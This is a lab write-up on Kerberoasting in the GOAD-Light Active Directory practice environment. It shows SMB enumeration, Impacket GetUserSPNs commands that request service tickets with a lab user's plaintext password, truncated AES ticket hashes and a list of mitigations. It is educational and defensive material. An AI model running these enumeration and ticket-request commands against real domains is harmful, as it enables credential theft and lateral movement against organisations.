### Kerberoasting

# Environment : GOAD-Light

# Theory

In this technique, we aim to crack a service's password. Every authenticated user can ask for a Service Ticket (ST). These ST are encrypted using the service's password hash. Those tickets can be cracked offline to retrieve a plaintext password for the service. 

Its technique is used to move laterally and sometimes to gain privileges, when the service has more privileges than the actual compromised account. Indeed, to realize that attack, we generally need to have a foothold on the AD environment and be connected to ask for a ST.

# Technique

First, to get a foothold on the network and compromise our first machine, we'll use the LLMNR Poisoning technique, which I already explained in another writeup. So I won't explain all the steps.

As usual, we start with the enumeration phase

```bash
└─$ nxc smb 192.168.56.0/24
SMB         192.168.56.22   445    CASTELBLACK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:CASTELBLACK) (domain:north.sevenkingdoms.local) (signing:False) (SMBv1:None)
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

Then we get the foothold using LLMNR Poisoning. With the credentials of the user, we can request accounts with an associated SPN. 

```bash
└─$ GetUserSPNs.py 'north.sevenkingdoms.local/robb.stark:<PASSWORD>' -dc-ip 192.168.56.11                             
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName                                 Name         MemberOf                                                    PasswordLastSet             LastLogon                   Delegation  
---------------------------------------------------  -----------  ----------------------------------------------------------  --------------------------  --------------------------  -----------
HTTP/eyrie.north.sevenkingdoms.local                 sansa.stark  CN=Stark,CN=Users,DC=north,DC=sevenkingdoms,DC=local        2026-11-30 12:22:13.785652  <never>                                 
CIFS/winterfell.north.sevenkingdoms.local            jon.snow     CN=Night Watch,CN=Users,DC=north,DC=sevenkingdoms,DC=local  2026-11-30 12:22:24.047360  <never>                     constrained 
HTTP/thewall.north.sevenkingdoms.local               jon.snow     CN=Night Watch,CN=Users,DC=north,DC=sevenkingdoms,DC=local  2026-11-30 12:22:24.047360  <never>                     constrained 
MSSQLSvc/castelblack.north.sevenkingdoms.local       sql_svc                                                                  2026-11-30 12:22:31.171185  2026-11-30 14:17:08.710212              
MSSQLSvc/castelblack.north.sevenkingdoms.local:1433  sql_svc                                                                  2026-11-30 12:22:31.171185  2026-11-30 14:17:08.710212 
```

We can request the ST using the following command :

```bash
└─$ GetUserSPNs.py 'north.sevenkingdoms.local/robb.stark:sexywolfy' -dc-ip 192.168.56.11 -request -outputfile ServiceTickets.txt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName                                 Name         MemberOf                                                    PasswordLastSet             LastLogon                   Delegation  
---------------------------------------------------  -----------  ----------------------------------------------------------  --------------------------  --------------------------  -----------
HTTP/eyrie.north.sevenkingdoms.local                 sansa.stark  CN=Stark,CN=Users,DC=north,DC=sevenkingdoms,DC=local        2026-11-30 12:22:13.785652  <never>                                 
CIFS/winterfell.north.sevenkingdoms.local            jon.snow     CN=Night Watch,CN=Users,DC=north,DC=sevenkingdoms,DC=local  2026-11-30 12:22:24.047360  <never>                     constrained 
HTTP/thewall.north.sevenkingdoms.local               jon.snow     CN=Night Watch,CN=Users,DC=north,DC=sevenkingdoms,DC=local  2026-11-30 12:22:24.047360  <never>                     constrained 
MSSQLSvc/castelblack.north.sevenkingdoms.local       sql_svc                                                                  2026-11-30 12:22:31.171185  2026-11-30 14:17:08.710212              
MSSQLSvc/castelblack.north.sevenkingdoms.local:1433  sql_svc                                                                  2026-11-30 12:22:31.171185  2026-11-30 14:17:08.710212              



[-] CCache file is not found. Skipping...
[-] Principal: north.sevenkingdoms.local\sansa.stark - Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
[-] Principal: north.sevenkingdoms.local\jon.snow - Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
[-] Principal: north.sevenkingdoms.local\sql_svc - Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)

└─$ cat ServiceTickets.txt

```

Unfortunately, I was unable to retrieve an rc4 ST hash. So I tried to retrieve AES hash.

```bash
└─$ GetUserSPNs.py 'north.sevenkingdoms.local/robb.stark:sexywolfy' -dc-ip 192.168.56.11 -request -outputfile ServiceTickets.txt -no-rc4
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName                                 Name         MemberOf                                                    PasswordLastSet             LastLogon                   Delegation  
---------------------------------------------------  -----------  ----------------------------------------------------------  --------------------------  --------------------------  -----------
HTTP/eyrie.north.sevenkingdoms.local                 sansa.stark  CN=Stark,CN=Users,DC=north,DC=sevenkingdoms,DC=local        2026-11-30 12:22:13.785652  <never>                                 
CIFS/winterfell.north.sevenkingdoms.local            jon.snow     CN=Night Watch,CN=Users,DC=north,DC=sevenkingdoms,DC=local  2026-11-30 12:22:24.047360  <never>                     constrained 
HTTP/thewall.north.sevenkingdoms.local               jon.snow     CN=Night Watch,CN=Users,DC=north,DC=sevenkingdoms,DC=local  2026-11-30 12:22:24.047360  <never>                     constrained 
MSSQLSvc/castelblack.north.sevenkingdoms.local       sql_svc                                                                  2026-11-30 12:22:31.171185  2026-11-30 14:17:08.710212              
MSSQLSvc/castelblack.north.sevenkingdoms.local:1433  sql_svc                                                                  2026-11-30 12:22:31.171185  2026-11-30 14:17:08.710212              



[-] CCache file is not found. Skipping...
                                                                                                                                                                                                                                           
└─$ cat ServiceTickets.txt
$krb5tgs$18$sansa.stark$NORTH.SEVENKINGDOMS.LOCAL$*north.sevenkingdoms.local/sansa.stark*$37a0a2b23a8[...]
$krb5tgs$18$jon.snow$NORTH.SEVENKINGDOMS.LOCAL$*north.sevenkingdoms.local/jon.snow*$b5a3063ca1b04a0[...]
$krb5tgs$18$sql_svc$NORTH.SEVENKINGDOMS.LOCAL$*north.sevenkingdoms.local/sql_svc*$04e6b8eee9ffb0119[...]
```

I tried to crack jon.snow ST hash, because according to the GOAD-Light official documentation, the account is vulnerable to Kerberoasting. Unfortunately, trying to crack an AES-256 hash, made my laptop crash 2 times. It also demonstrate that heightening the hash algorithm to AES-128 or AES-256 is a good mitigation.

# Mitigations

- Use a Group Managed Service Account (gMSA). This is a service that automatically manage the Windows service account's password, making it long, complex and rotates following a policy.
- Use a strong long and unique passsword when gMSA is not feasible.
- Apply least privileges policy.
- Prefer AES over RC4. 
